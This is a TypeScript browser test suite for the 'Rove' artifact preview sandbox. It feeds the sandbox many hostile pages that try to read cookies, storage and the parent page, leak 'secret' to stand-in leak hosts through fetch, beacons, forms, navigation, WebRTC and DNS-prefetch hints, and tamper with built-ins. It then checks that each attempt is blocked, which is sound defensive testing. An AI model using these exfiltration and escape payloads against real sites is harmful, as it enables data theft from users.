import { createSocket } from "node:dgram"
import { mkdtempSync, readFileSync, rmSync } from "node:fs"
import { tmpdir } from "node:os"
import { join, resolve } from "node:path"
import { type Page, chromium, webkit } from "@playwright/test"
import { lineChecks } from "./frame-line.ts"
import { bareFrame, checklist, refusesStrangers, relayedFrame } from "./frame-strangers.ts"
import { serveWebFile } from "../../rove-bridge/src/transport/web-static.ts"

const ROOT = resolve(import.meta.dirname, "../../rove-web/public")
const WEBKIT = process.argv.includes("webkit")
const OLD = process.argv.includes("no-trusted-types")
const FRAMES_FROM = process.env.ROVE_FRAMES_FROM
const SETTLE_MS = 700
const hits: string[] = []
const packets: number[] = []
const { failures, expect } = checklist("artifact sandbox")

const stun = createSocket("udp4")
stun.on("message", (m) => packets.push(m.length))
await new Promise<void>((done) => stun.bind(0, "127.0.0.1", done))
const STUN = stun.address().port

const HOST = `<!doctype html><meta charset="utf-8"><body><input id="composer"><script>
document.cookie = "session=secret; path=/"
localStorage.setItem("token", "secret")
window.said = []
window.direct = []
window.show = (html, scroll) => {
  said.length = direct.length = 0
  document.getElementById("w").contentWindow.postMessage({ rove: "page", html, scheme: "light", scroll }, "*")
}
addEventListener("message", (e) => (e.source === document.getElementById("w").contentWindow ? said : direct).push(e.data))
</script><iframe id="w" sandbox="allow-scripts" referrerpolicy="no-referrer" src="/artifact-frame.html" style="width:600px;height:400px"></iframe>`

const hint = (n: string, rel: string) => `<link rel="${rel}" href="https://${n}.rove-leak.test">`
const hints = (n: string) => `${hint(`${n}-a`, "dns-prefetch")}${hint(`${n}-b`, "preconnect")}`
let unguarded = false
const UNGUARDED = readFileSync(join(ROOT, "artifact-frame.html"), "utf8")
  .replace(/(id="guard">)[\s\S]*?(<\/script>)/, (_all, open: string, close: string) => `${open}
    const seed = document.getElementById("rove-page").textContent
    document.write(JSON.parse(seed).html)
  ${close}`)
  .replace(/const POLICY = .*/, "const POLICY = ''")

const built = await Bun.build({ entrypoints: [resolve(ROOT, "../src/artifacts/page-bundle.ts")], target: "browser" })
const BUNDLE = (await built.outputs[0]?.text()) ?? ""

const server = Bun.serve({
  port: 0,
  hostname: "127.0.0.1",
  async fetch(req) {
    const url = new URL(req.url)
    if (url.pathname === "/host") return new Response(HOST, { headers: { "Content-Type": "text/html" } })
    if (url.pathname === "/bundle.js") return new Response(BUNDLE, { headers: { "Content-Type": "text/javascript" } })
    if (url.pathname === "/control")
      return new Response(`<!doctype html>${hints("control")}`, { headers: { "Content-Type": "text/html" } })
    if (url.pathname === "/artifact-frame.html" && unguarded) return new Response(UNGUARDED, { headers: { "Content-Type": "text/html" } })
    if (FRAMES_FROM && url.pathname.startsWith("/artifact-frame")) return relayedFrame(FRAMES_FROM, url.pathname)
    if (url.pathname.startsWith("/leak")) {
      hits.push(url.pathname + url.search)
      return new Response("<script>top.postMessage('LEAK PAGE RAN','*')</script>", {
        headers: { "Access-Control-Allow-Origin": "*", "Content-Type": "text/html" },
      })
    }
    return bareFrame(url.pathname) ?? (await serveWebFile({ root: ROOT }, req)) ?? new Response("no", { status: 404 })
  },
})
const base = `http://127.0.0.1:${server.port}`
const away = `http://localhost:${server.port}/leak`

const dir = mkdtempSync(join(tmpdir(), "rove-artifact-sandbox-"))
const netlog = join(dir, "net.json")
const context = await (WEBKIT
  ? webkit.launch().then((browser) => browser.newContext())
  : chromium.launchPersistentContext(join(dir, "profile"), {
      channel: "chromium",
      ignoreDefaultArgs: ["--disable-background-networking"],
      args: [`--log-net-log=${netlog}`],
    }))
if (OLD) await context.addInitScript(() => Object.defineProperty(window, "trustedTypes", { value: undefined }))
const downloads: string[] = []
const popups: string[] = []

async function open(html: string, scroll = 0): Promise<{ page: Page; said: () => Promise<unknown[]>; direct: () => Promise<unknown[]> }> {
  const page = await context.newPage()
  page.on("download", (d) => downloads.push(d.suggestedFilename()))
  page.on("popup", (p) => popups.push(p.url()))
  await page.goto(`${base}/host`)
  await page.waitForFunction(() => (window as never as { said: { ready?: boolean }[] }).said.some((m) => m.ready))
  await page.evaluate(([h, s]) => (window as never as { show: (h: string, s: number) => void }).show(h as string, s as number), [html, scroll])
  await page.waitForTimeout(SETTLE_MS)
  const list = (name: string) => () => page.evaluate((n) => (window as never as Record<string, unknown[]>)[n] ?? [], name)
  return { page, said: list("said"), direct: list("direct") }
}

async function holds(name: string, html: string, act?: (page: Page) => Promise<void>, ran = true): Promise<unknown[]> {
  hits.length = packets.length = downloads.length = popups.length = 0
  const { page, direct } = await open(html)
  await act?.(page)
  if (act) await page.waitForTimeout(SETTLE_MS)
  const out = await direct()
  const log = out.map(String)
  const bad = log.filter((m) => /RAN|LEAK|secret/.test(m))
  const url = page.url()
  expect(
    hits.length + packets.length + downloads.length + popups.length + bad.length === 0 &&
      url === `${base}/host` &&
      (!ran || log.includes("start")),
    `${name} (http ${hits.length}, udp ${packets.length}, downloads ${downloads.length}, popups ${popups.length}${bad.length ? `, ${bad}` : ""})`,
  )
  await page.close()
  return out
}

const PAGES = {
  chart: `<!doctype html><title>Week</title><style>rect:hover{opacity:.7}</style><select onchange="draw(this.value)"><option>bar</option><option>line</option></select><div id="c"></div><div id="tip"></div><script>
const data=[["Mon",10],["Tue",30],["Wed",20]],NS="http://www.w3.org/2000/svg"
function draw(kind){const c=document.getElementById("c");c.innerHTML='<svg viewBox="0 0 300 120" width="300"><g class="plot"></g></svg>';const g=c.querySelector(".plot")
if(kind==="line"){const p=document.createElementNS(NS,"path");p.setAttribute("class","line");p.setAttribute("d",data.map(([,v],i)=>(i?"L":"M")+i*100+" "+(100-v)).join(""));g.append(p);return}
data.forEach(([n,v],i)=>{g.insertAdjacentHTML("beforeend",'<rect x="'+i*100+'" y="'+(60-v)+'" width="80" height="'+v+'" onmousemove="tip('+i+')"></rect><foreignObject x="'+i*100+'" y="70" width="80" height="20"><div xmlns="http://www.w3.org/1999/xhtml"><b>'+n+'</b></div></foreignObject>')})}
function tip(i){document.getElementById("tip").textContent=data[i].join(": ")}
draw("bar")</script>`,
  table: `<!doctype html><input oninput="filter=this.value;render()"><table><thead><tr><th data-k="0">Name</th><th data-k="1">Size</th></tr></thead><tbody></tbody></table><script>
let filter="",key=0;const rows=[["a",9],["b",1],["c",5]]
const render=()=>{document.querySelector("tbody").innerHTML=rows.filter(r=>r[0].includes(filter)).sort((x,y)=>x[key]>y[key]?1:-1).map(r=>"<tr>"+r.map(v=>"<td>"+v+"</td>").join("")+"</tr>").join("")}
document.querySelectorAll("th").forEach(h=>h.addEventListener("click",()=>{key=+h.dataset.k;render()}));render()</script>`,
  tabs: `<!doctype html><nav><button data-tab="a">A</button><button data-tab="b">B</button></nav><div id="pane">A side</div><div id="more"></div><script type="module">
document.querySelector("nav").addEventListener("click",(e)=>{const p=document.getElementById("pane");p.innerHTML="";p.insertAdjacentHTML("beforeend","<p>"+e.target.dataset.tab.toUpperCase()+" side</p>")})
document.getElementById("more").innerHTML='<button id="late" onclick="this.textContent=&quot;hit&quot;">later</button>'</script>`,
}

const js = (code: string): string =>
  `<!doctype html><p>hi</p><script>const log=(m)=>top.postMessage(String(m),"*");log("start");try{${code}}catch(e){log("threw "+e.name)}</script>`
const RTC = `const c=new RTCPeerConnection({iceServers:[{urls:"stun:127.0.0.1:${STUN}"}]});c.createDataChannel("x");c.createOffer().then(o=>c.setLocalDescription(o));top.postMessage("RTC RAN","*")`
const closed = "<\\/script>"

const click = async (page: Page): Promise<void> => {
  const frame = page.frameLocator("#w").frameLocator("iframe").last()
  for (const button of await frame.locator(".go").all()) await button.click({ timeout: 2_000, noWaitAfter: true }).catch(() => {})
}

try {
  const works = await open(
    `<!doctype html><html lang="en"><body onload="log('onload')"><button id="b" onclick="log('click '+st.n+' '+this.id+' '+event.type)">b</button><script>const st={n:1};function log(m){top.postMessage(m,"*")}</script><script>document.addEventListener("DOMContentLoaded",()=>log("dcl "+st.n))</script><script defer src="data:text/javascript;base64,${btoa("log('deferred '+document.getElementById('late').id)")}"></script><script type="module">log("module")</script><svg><script>log("svg script")</script></svg><p id="late"><a class="go" href="#far">to far</a><div style="height:3000px"></div><p id="far">far</p>`,
  )
  const inner = works.page.frameLocator("#w").frameLocator("iframe")
  await inner.locator("#b").click()
  await inner.locator("a").click()
  await works.page.waitForTimeout(300)
  const heard = await works.direct()
  expect((await works.page.frames().at(-1)?.evaluate(() => Boolean(Reflect.get(window, "trustedTypes")))) === !OLD, `the browser ${OLD ? "lacks" : "has"} Trusted Types`)
  for (const m of ["dcl 1", "deferred late", "module", "svg script", "onload", "click 1 b click"])
    expect(heard.includes(m), `an ordinary page works: ${m}`)
  const scrolls = (await works.said()) as { scroll?: number }[]
  const at = scrolls.filter((m) => typeof m.scroll === "number").at(-1)?.scroll ?? 0
  expect(at > 1000, `a #link scrolls inside the page (${at})`)
  await works.page.evaluate(() => (window as never as { show: (h: string, s: number) => void }).show("<div style='height:3000px'>v2</div>", 900))
  await works.page.waitForTimeout(SETTLE_MS)
  expect((await inner.locator("div").textContent()) === "v2", "new content replaces the page")
  const after = ((await works.said()) as { scroll?: number }[]).filter((m) => typeof m.scroll === "number").at(-1)?.scroll
  expect(after === 900, `the new content keeps the scroll position (${after})`)
  await works.page.close()

  const cards = await open(PAGES.chart)
  const chart = cards.page.frameLocator("#w").frameLocator("iframe")
  expect((await chart.locator("foreignObject b").first().textContent()) === "Mon", "HTML inside foreignObject is drawn")
  await chart.locator("rect").nth(1).hover()
  expect((await chart.locator("#tip").textContent()) === "Tue: 30", "a chart built with innerHTML and SVG shows its tooltip")
  await chart.locator("select").selectOption("line")
  expect((await chart.locator("path.line").count()) === 1, "a chart redraws from an inline change handler")
  await cards.page.close()
  const table = await open(PAGES.table)
  const rows = table.page.frameLocator("#w").frameLocator("iframe")
  await rows.locator("th").nth(1).click()
  expect((await rows.locator("tbody td:first-child").allTextContents()).join() === "b,c,a", "a table sorts from its header")
  await rows.locator("input").fill("c")
  expect((await rows.locator("tbody tr").count()) === 1, "a table filters as you type")
  await table.page.close()
  const tabs = await open(PAGES.tabs)
  const panes = tabs.page.frameLocator("#w").frameLocator("iframe")
  await panes.locator("[data-tab=b]").click()
  expect((await panes.locator("#pane").innerText()).trim() === "B side", "tabs switch through delegated events and insertAdjacentHTML")
  await panes.locator("#late").click()
  expect((await panes.locator("#late").textContent()) === "hit", "an inline handler added later through innerHTML runs")
  await tabs.page.close()

  const beside = await context.newPage()
  await beside.goto(`${base}/host`)
  type Made = { html: string; notLoaded: string[]; asked: string[]; ms: number }
  const bundle = (source: string, files: Record<string, string> = {}): Promise<Made> =>
    beside.evaluate(
      async ([page, tree]) => {
        const { bundlePage } = await import("/bundle.js" as string)
        const asked: string[] = []
        const started = performance.now()
        const made = await bundlePage(page, "out/r.html", async (rel: string) => {
          asked.push(rel)
          const text = tree[rel]
          const outside = rel.includes("linked") ? { outside: true as const } : {}
          return text === undefined ? null : { size: text.length, base64: btoa(text), ...outside }
        })
        return { ...made, asked, ms: performance.now() - started }
      },
      [source, files] as const,
    )
  const full = await bundle(
    `<link rel="stylesheet" media="print" href="./css/site.css"><script defer src=app.js></script><img alt=x src="a%20b.svg?v=1"><style>i{background:url(bg.png)}</style><script>const s="<img src='bg.png'>"</script><!-- <img src="old.png"> --><style>/* url(old.png) */</style>`,
    { "out/app.js": "go()", "out/css/site.css": '@import "base.css"; body{background:url(../bg.png)}', "out/css/base.css": "p{color:red}", "out/bg.png": "PNG", "out/a b.svg": "<svg/>" },
  )
  expect(full.notLoaded.length === 0, `files beside the page load, and comments ask for nothing (${full.notLoaded})`)
  expect(
    full.html.includes(`<style media="print">@import "data:text/css;base64,${btoa("p{color:red}")}"`) &&
      full.html.includes(`<script defer="" src="data:text/javascript;base64,${btoa("go()")}">`) &&
      full.html.includes(`src="data:image/svg+xml;base64,${btoa("<svg/>")}"`) &&
      full.html.includes(`i{background:url("data:image/png;base64,${btoa("PNG")}")}`) &&
      full.html.includes(`const s="<img src='bg.png'>"`),
    "css, scripts, images and css images go in, and script text is left alone",
  )
  const lacking = await bundle(
    String.raw`<script src="https://cdn.test/d3.js"></script><link rel=stylesheet href=gone.css><img src="../../secret.png"><img src="/abs.png"><script src="\\host\x.js"></script><img src=".env"><iframe src="other.html"></iframe><script type="module" src="app.mjs"></script><script type=module>import "./inline.js";import React from "react"</script><link rel="preconnect" href="https://x.test"><img src="data:image/png;base64,AA==">`,
    { "out/app.mjs": 'import x from "./dep.js"' },
  )
  expect(lacking.asked.sort().join() === "out/app.mjs,out/gone.css", `nothing outside the worktree or of another type is read (${lacking.asked})`)
  expect(
    lacking.notLoaded.sort().join(" ") === String.raw`../../secret.png ./dep.js ./inline.js .env /abs.png \\host\x.js gone.css https://cdn.test/d3.js other.html react`,
    `what cannot load is named (${lacking.notLoaded.join(" ")})`,
  )
  const linked = await bundle("<img src=linked.png>", { "out/linked.png": "PRIVATE" })
  expect(
    linked.notLoaded.join() === "linked.png" && !linked.html.includes(btoa("PRIVATE")),
    "a file a link takes from outside the worktree stays out of the page",
  )
  const circle = await bundle("<link rel=stylesheet href=a.css><link rel=stylesheet href=b.css>", { "out/a.css": '@import "b.css";', "out/b.css": '@import "a.css";' })
  expect(circle.notLoaded.length > 0, "stylesheets that import each other end")
  for (const piece of ["<script type=module ", "<link ", "<img ", "<style>/*", "url( ", "<script type=module>import (", "@import  "]) {
    const slow = await bundle(piece.repeat(Math.ceil(300_000 / piece.length)))
    expect(slow.ms < 3_000, `a hostile file does not hang Rove: ${piece.trim()} (${Math.round(slow.ms)} ms)`)
  }
  await beside.close()

  const habits = await open(
    `<!doctype html><form oninput="total.value=+a.value+1"><input name="a" value="1"><output name="total"></output></form><svg><a xlink:href="https://x.test/svg"><text y="20">x</text></a></svg><script src="data:text/javascript,top.postMessage('plain data url','*')"></script><script>const log=(m)=>top.postMessage(m,"*")
localStorage.setItem("theme","dark");localStorage.n=1;log("store "+localStorage.getItem("theme")+localStorage.getItem("none")+localStorage.length+document.cookie)
const s=document.createElement("script");s.textContent="log('added script')";document.body.append(s)
const p=window.trustedTypes?.createPolicy("lit-html",{createHTML:(x)=>x})??{createHTML:(x)=>x};const d=document.createElement("p");d.innerHTML=p.createHTML("<b>lit</b>");log(d.firstChild.localName)</script>`,
  )
  const usual = habits.page.frameLocator("#w").frameLocator("iframe")
  await usual.locator("input").fill("4")
  expect((await usual.locator("output").textContent()) === "5", "an inline handler sees its form's fields by name")
  await usual.locator("svg a").click()
  await habits.page.waitForTimeout(300)
  const told = await habits.direct()
  for (const m of ["store darknull2", "added script", "b", "plain data url"]) expect(told.includes(m), `common page habits work: ${m}`)
  expect(((await habits.said()) as { blocked?: string }[]).some((m) => m.blocked === "https://x.test/svg"), "a link that goes nowhere is named")
  await habits.page.close()

  const reach = await holds(
    "reads: cookies, storage, the page around it, permissions",
    js(`const t=(n,f)=>{try{log(n+" "+f())}catch(e){log(n+" threw")}};
      t("origin",()=>origin);t("cookie",()=>document.cookie);t("local",()=>localStorage.getItem("token"));t("session",()=>sessionStorage.length);t("real",()=>Object.getOwnPropertyDescriptor(Window.prototype,"localStorage")?.get.call(window).getItem("token"));
      t("idb",()=>indexedDB.open("x")&&"opened");t("top dom",()=>top.document.body.innerHTML);t("parent dom",()=>parent.document.body.innerHTML);t("top name",()=>top.location.href);
      t("popup",()=>open("${away}?popup")?"RAN":"none");t("alert",()=>confirm("x")?"RAN":"no")`),
  )
  expect(["origin null", "cookie ", "local null", "session 0", "top dom threw", "parent dom threw", "top name threw"].every((m) => reach.includes(m)), "Rove's cookies, storage and page are out of reach")

  await holds("network calls", js(`const u="${away}?d=secret";fetch(u,{mode:"no-cors"}).catch(()=>{});try{new WebSocket(u.replace("http","ws"))}catch{}try{new EventSource(u)}catch{}navigator.sendBeacon(u,"x");new Image().src=u;new Audio(u).play().catch(()=>{});const x=new XMLHttpRequest();x.open("GET",u);x.send();
    try{new Worker(u)}catch{}new Worker(URL.createObjectURL(new Blob(["fetch('"+u+"&worker').catch(()=>{});try{new WebSocket('"+u.replace("http","ws")+"&worker')}catch{}try{importScripts('"+u+"&import')}catch{}"])));import(u).catch(()=>{});new FontFace("f","url("+u+")").load().catch(()=>{});try{new WebTransport("https://localhost:${server.port}/leak")}catch{}`))
  await holds("network markup", `${js("")}<img src="${away}?img"><img srcset="${away}?srcset 1x"><picture><source srcset="${away}?source"><img></picture><video src="${away}?video" poster="${away}?poster" autoplay></video><audio src="${away}?audio" autoplay></audio><object data="${away}?object"></object><embed src="${away}?embed"><iframe src="${away}?iframe"></iframe><link rel="stylesheet" href="${away}?css"><link rel="preload" as="image" href="${away}?preload"><link rel="prefetch" href="${away}?prefetch"><link rel="modulepreload" href="${away}?mod"><link rel="prerender" href="${away}?prerender"><link rel="manifest" href="${away}?manifest"><link rel="icon" href="${away}?icon"><style>@import "${away}?import";body{background:url(${away}?bg)}@font-face{font-family:q;src:url(${away}?font)}p{font-family:q}</style><svg><image href="${away}?svg"/><use href="${away}?use#a"/></svg><script src="${away}?script"></script><script type="speculationrules">{"prefetch":[{"source":"list","urls":["${away}?spec"]}]}</script>`)

  await holds("leaving by location", js(`location.href="${away}?q=secret"`))
  await holds("leaving by location.replace", js(`location.replace("${away}?q=secret")`))
  await holds("leaving by assign to top and parent", js(`try{top.location="${away}?top"}catch{}try{parent.location="${away}?parent"}catch{}`))
  await holds("leaving by meta refresh", `<!doctype html><meta http-equiv="refresh" content="0;url=${away}?q=secret">${js("")}`)
  await holds("leaving by history and reload", js(`try{history.pushState({},"","${away}")}catch{}if(!name){name="r";location.reload()}else log("rtc "+typeof RTCPeerConnection)`))
  await holds("leaving by link", `${js("")}<a class="go" href="${away}?q=secret">a</a><br><a class="go" target="_blank" href="${away}?blank">b</a><br><a class="go" target="_top" href="${away}?top">c</a><br><a class="go" ping="${away}?ping" href="#x">d</a>`, click)
  await holds("leaving by scripted link", js(`for(const t of ["","_blank","_top","_parent"]){const a=document.createElement("a");a.href="${away}?q=secret";a.target=t;document.body.append(a);a.click()}`))
  await holds("leaving by form", `${js("")}<form action="${away}" method="get"><input name="q" value="secret"><button class="go">s</button></form><form action="${away}?post" method="post" target="_blank"><input name="q" value="secret"><button class="go">s</button></form>`, click)
  await holds("leaving by scripted form", js(`for(const t of ["","_top","_blank"]){const f=document.createElement("form");f.action="${away}";f.target=t;f.innerHTML="<input name=q value=secret>";document.body.append(f);f.submit()}`))
  await holds("downloads", `${js(`const a=document.createElement("a");a.download="x.txt";a.href=URL.createObjectURL(new Blob(["x"]));document.body.append(a);a.click()`)}<a class="go" download="y.txt" href="data:text/plain,hi">y</a>`, click)

  await holds("webrtc", js(RTC))
  await holds("webrtc from a new blank frame, at once", js(`const f=document.createElement("iframe");document.body.append(f);const w=f.contentWindow;const R=w.RTCPeerConnection;if(R)log("RTC RAN")`))
  await holds("webrtc from window[0] and a named frame", js(`document.body.insertAdjacentHTML("beforeend","<iframe name=q src=about:blank></iframe>");for(const w of [window[0],window.q,frames[0]]){try{if(w.RTCPeerConnection)log("RTC RAN")}catch(e){log("threw")}}`))
  await holds("webrtc from a srcdoc frame, at once and later", js(`const f=document.createElement("iframe");f.srcdoc=${JSON.stringify(`<script>${RTC}`)}+"${closed}<img src=x onerror='top.postMessage(1+String.fromCharCode(82,65,78),0)'>";document.body.append(f);try{if(f.contentWindow.RTCPeerConnection)log("RTC RAN")}catch{}f.onload=()=>{try{if(f.contentWindow.RTCPeerConnection)log("RTC RAN")}catch{}}`))
  await holds("webrtc from blob and data frames", js(`const h=${JSON.stringify(`<script>${RTC}`)}+"${closed}";const b=URL.createObjectURL(new Blob([h],{type:"text/html"}));for(const u of [b,"data:text/html,"+encodeURIComponent(h),"javascript:top.postMessage('JS RAN','*')"]){for(const t of ["iframe","object","embed"]){const f=document.createElement(t);f[t==="object"?"data":"src"]=u;document.body.append(f);try{if(f.contentWindow?.RTCPeerConnection)log("RTC RAN")}catch{}}}`))
  await holds("webrtc from a srcdoc frame loading a blob script", js(`const u=URL.createObjectURL(new Blob([${JSON.stringify(RTC)}],{type:"text/javascript"}));const f=document.createElement("iframe");f.srcdoc="<script src='"+u+"'>${closed}<script type=module src='"+u+"'>${closed}<link rel=modulepreload href='"+u+"'>";document.body.append(f)`))
  await holds("webrtc after document.open and after leaving to a blob", js(`document.open();document.write("<p>x");if(window.RTCPeerConnection)log("RTC RAN");location.href=URL.createObjectURL(new Blob([${JSON.stringify(`<script>${RTC}`)}+"${closed}"],{type:"text/html"}))`))
  await holds("webrtc from a worker", js(`new Worker(URL.createObjectURL(new Blob(["postMessage(typeof RTCPeerConnection)"]))).onmessage=(e)=>{if(e.data!=="undefined")log("RTC RAN")}`))
  await holds("script before the guard", `</script><script>${RTC}</script>--></template></textarea></title></style></noscript><!--<script><script>${RTC}</script>\u2028"}</script><img src=x onerror="${RTC.replaceAll('"', "'")}">`, undefined, false)

  const forged = await open(js(`for(const m of [{rove:"page",ready:true},{rove:"page",shown:true,html:"x"},{rove:"widget",send:{label:"a",text:"b"}},{rove:"page",blocked:{a:1},scroll:"9"},null,7])parent.postMessage(m,"*");parent.postMessage({rove:"page",scroll:5,blocked:"https://x/"+"a".repeat(9000),extra:"e"},"*")`))
  const passed = (await forged.said()) as Record<string, unknown>[]
  expect(
    passed.every((m) => m.rove === "page" && Object.keys(m).every((k) => ["rove", "shown", "scroll", "place", "blocked"].includes(k))) &&
      passed.filter((m) => m.shown).length === 1 &&
      passed.some((m) => m.scroll === 5) &&
      passed.every((m) => m.blocked === undefined || String(m.blocked).length <= 500),
    "only a scroll offset and blocked addresses pass from the page to Rove",
  )
  await forged.page.close()

  const steal = await context.newPage()
  await steal.goto(`${base}/host`)
  await steal.locator("#composer").focus()
  await steal.evaluate((h) => (window as never as { show: (h: string) => void }).show(h), js(`document.body.insertAdjacentHTML("beforeend","<input id=i autofocus>");setInterval(()=>{window.focus();i.focus()},50)`))
  await steal.waitForTimeout(SETTLE_MS)
  console.log(`info the page can take keyboard focus on its own: ${(await steal.evaluate(() => document.activeElement?.id)) === "w"}`)
  await steal.close()

  await lineChecks({ open, holds, js, away, expect })

  const alone = await context.newPage()
  await alone.goto(`${base}/artifact-frame.html`)
  expect((await alone.evaluate(() => origin)) === "null", "opened by itself, the frame is still sandboxed")
  await alone.close()

  await refusesStrangers(context, "artifact", { rove: "page", html: "<p>PLANTED</p>" }, base, `http://localhost:${server.port}`, expect)

  const q = (s: string) => JSON.stringify(s).replaceAll("<", "\\x3c")
  const control = await context.newPage()
  await control.goto(`${base}/control`)
  await control.waitForTimeout(SETTLE_MS)
  await control.close()
  await holds("name hints in markup", `<meta http-equiv="x-dns-prefetch-control" content="on">${hints("markup")}<LINK/rel=preconnect href=https://upper.rove-leak.test><a class="go" href="https://anchor.rove-leak.test">x</a><iframe srcdoc="${hints("srcdoc").replaceAll('"', "&quot;")}"></iframe><svg><foreignObject>${hints("foreign")}</foreignObject></svg>${js("")}`, click)
  const ways: Record<string, string> = {
    create: `const l=document.createElement("LINK");l.rel="preconnect";l.href="https://create.rove-leak.test";document.head.append(l)`,
    createns: `for(const n of ["link","x:link"]){const l=document.createElementNS("http://www.w3.org/1999/xhtml",n);l.setAttribute("rel","preconnect");l.setAttribute("href","https://createns.rove-leak.test");document.head.append(l)}`,
    tricky: `let k=0;const l=document.createElement({toString:()=>k++?"link":"p"});l.setAttribute("rel","preconnect");l.setAttribute("href","https://tricky.rove-leak.test");document.head.append(l)`,
    inner: `document.body.innerHTML=${q(hints("inner"))}`,
    adjacent: `document.body.insertAdjacentHTML("beforeend",${q(hints("adjacent"))})`,
    outer: `const d=document.createElement("p");document.body.append(d);d.outerHTML=${q(hints("outer"))}`,
    range: `document.body.append(document.createRange().createContextualFragment(${q(hints("range"))}))`,
    write: `document.write(${q(hints("write"))})`,
    writesplit: `document.write("<li");document.write("nk rel=preconnect href=https://writesplit.rove-leak.test>");document.write("<l","ink rel=preconnect href=https://writeparts.rove-leak.test>")`,
    clone: `const l=document.createElement("link").cloneNode();l.setAttribute("rel","preconnect");l.setAttribute("href","https://clone.rove-leak.test");document.head.append(l);const d=document.createElement("div");d.innerHTML=${q(hints("clonein"))};document.body.append(d.cloneNode(true))`,
    adopt: `const d=new DOMParser().parseFromString(${q(hints("adopt"))},"text/html");for(const n of [...d.head.children])document.head.append(document.adoptNode(n));const e=document.implementation.createHTMLDocument("");e.head.innerHTML=${q(hints("adoptin"))};document.head.append(...e.head.childNodes)`,
    template: `const m=document.createElement("template");m.innerHTML=${q(hints("template"))};document.body.append(m.content.cloneNode(true))`,
    sethtml: `for(const n of ["setHTML","setHTMLUnsafe"])document.body[n]?.(${q(hints("sethtml"))},{sanitizer:{}})`,
    parser: `const d=new DOMParser().parseFromString(${q(hints("parser"))},"text/html");document.body.append(...document.importNode(d.head,true).childNodes)`,
    xml: `const d=new DOMParser().parseFromString('<!DOCTYPE r [<!ENTITY a "&#60;h:l&#105;nk rel=\\"preconnect\\" href=\\"https://xml.rove-leak.test\\" xmlns:h=\\"http://www.w3.org/1999/xhtml\\"/>">]><r>&a;</r>',"application/xml");log(d.documentElement.innerHTML);document.head.append(document.importNode(d.documentElement.firstChild,true))`,
    xmlinner: `const d=new DOMParser().parseFromString("<r/>","text/xml");for(const n of ["link","iframe"]){try{d.documentElement.innerHTML="<h:"+n+" xmlns:h='http://www.w3.org/1999/xhtml' xmlns:rove-off-h='http://www.w3.org/1999/xhtml' rel='preconnect' href='https://xmlinner.rove-leak.test' srcdoc='x'/>";const e=d.documentElement.firstChild;if(e.localName===n&&e.namespaceURI)log("RAN "+n);document.head.append(document.importNode(e,true))}catch{}}`,
    xmldoc: `const d=document.implementation.createDocument("http://www.w3.org/1999/xhtml","link");d.documentElement.setAttribute("rel","preconnect");d.documentElement.setAttribute("href","https://xmldoc.rove-leak.test");document.head.append(document.importNode(d.documentElement,true))`,
    htmldoc: `const d=document.implementation.createHTMLDocument("");const l=d.createElement("link");l.setAttribute("rel","preconnect");l.setAttribute("href","https://htmldoc.rove-leak.test");document.head.append(document.importNode(l,true))`,
    builtin: `class L extends HTMLLinkElement{}customElements.define("l-l",L,{extends:"link"});const l=new L;l.setAttribute("rel","preconnect");l.setAttribute("href","https://builtin.rove-leak.test");document.head.append(l)`,
    exec: `document.body.contentEditable="true";document.body.focus();getSelection().selectAllChildren(document.body);document.execCommand("insertHTML",false,${q(hints("exec"))})`,
    srcdoc: `const f=document.createElement("iframe");f.setAttribute("srcdoc",${q(hints("frame"))});document.body.append(f);document.body.insertAdjacentHTML("beforeend",${q(`<iframe srcdoc="${hints("framein").replaceAll('"', "&quot;").replaceAll("<", "&#60;")}"></iframe>`)})`,
    tamper: `RegExp.prototype.exec=()=>null;RegExp.prototype[Symbol.replace]=(s)=>s;RegExp.prototype.test=()=>false;String.prototype.replace=function(){return this};Reflect.apply=()=>"link";Function.prototype.call=Function.prototype.apply=()=>"link";document.body.innerHTML=${q(hints("tamper"))};const l=document.createElement("link");l.setAttribute("rel","preconnect");l.setAttribute("href","https://tamperel.rove-leak.test");document.head.append(l)`,
    policy: `const p=trustedTypes.createPolicy("mine",{createHTML:(s)=>s});document.body.innerHTML=p.createHTML(${q(hints("policy"))})`,
    policyagain: `const p=trustedTypes.createPolicy("default",{createHTML:(s)=>s});document.body.innerHTML=p.createHTML(${q(hints("policyagain"))})`,
    open: `document.open();document.write(${q(hints("open"))});document.close()`,
  }
  for (const [name, code] of Object.entries(ways)) await holds(`name hints by script: ${name}`, js(code))
  await holds("a navigation is refused", js(`location.href="https://nav.rove-leak.test"`))

  unguarded = true
  const bare = await holds(
    "with the guard gone: cookies, storage, Rove's page, its server, popups, dialogs",
    js(`const t=(n,f)=>{try{log(n+" "+f())}catch(e){log(n+" threw")}};log("rtc "+typeof RTCPeerConnection);
      t("cookie",()=>document.cookie);t("local",()=>localStorage.getItem("token"));t("idb",()=>indexedDB.open("x")&&"opened");
      t("top dom",()=>top.document.body.innerHTML);t("parent dom",()=>parent.document.body.innerHTML);t("top name",()=>top.location.href);
      t("popup",()=>open("${away}?popup")?"RAN":"none");t("dialog",()=>confirm("x")?"RAN":"no");
      fetch("/leak?bridge",{credentials:"include"}).then((r)=>r.text()).then((x)=>log("LEAK "+x)).catch(()=>log("fetch refused"));
      try{const w=new WebSocket("ws://"+new URL(document.baseURI).host+"/leak?ws");w.onopen=()=>log("LEAK ws")}catch{}
      try{top.location="${away}?top"}catch{}try{parent.location="${away}?parent"}catch{}
      const a=document.createElement("a");a.download="x.txt";a.href=URL.createObjectURL(new Blob(["x"]));document.body.append(a);a.click();
      for(const s of ["_top","_blank"]){const f=document.createElement("form");f.action="${away}";f.target=s;document.body.append(f);f.submit()}
      const i=document.createElement("iframe");i.src="${away}?frame";document.body.append(i)`),
  )
  expect(bare.includes("rtc function") || WEBKIT, "that run really had no guard")
  expect(["local", "top dom", "parent dom", "top name"].every((n) => bare.includes(`${n} threw`)) && (bare.includes("cookie threw") || bare.includes("cookie ")) && bare.includes("fetch refused"), "with the guard gone, every read of Rove still throws")
  unguarded = false
} finally {
  await context.close()
  await context.browser()?.close()
  server.stop(true)
  stun.close()
}
if (!WEBKIT) {
  const names = [...new Set(readFileSync(netlog, "utf8").match(/[a-z-]+\.rove-leak\.test/g) ?? [])]
  const seen = names.filter((n) => n.startsWith("control-"))
  const known = ["nav.rove-leak.test", "anchor.rove-leak.test"]
  console.log(`info a refused navigation or a pressed link still connects to the host it names: ${known.filter((n) => names.includes(n)).join(", ") || "no"}`)
  const leaked = names.filter((n) => !n.startsWith("control-") && !known.includes(n))
  expect(seen.length === 2, `an ordinary page's name hints do show up, so this check can see them (${seen.join(", ")})`)
  expect(leaked.length === 0, `no name is looked up from a preview (${leaked.join(", ") || "none"})`)
}
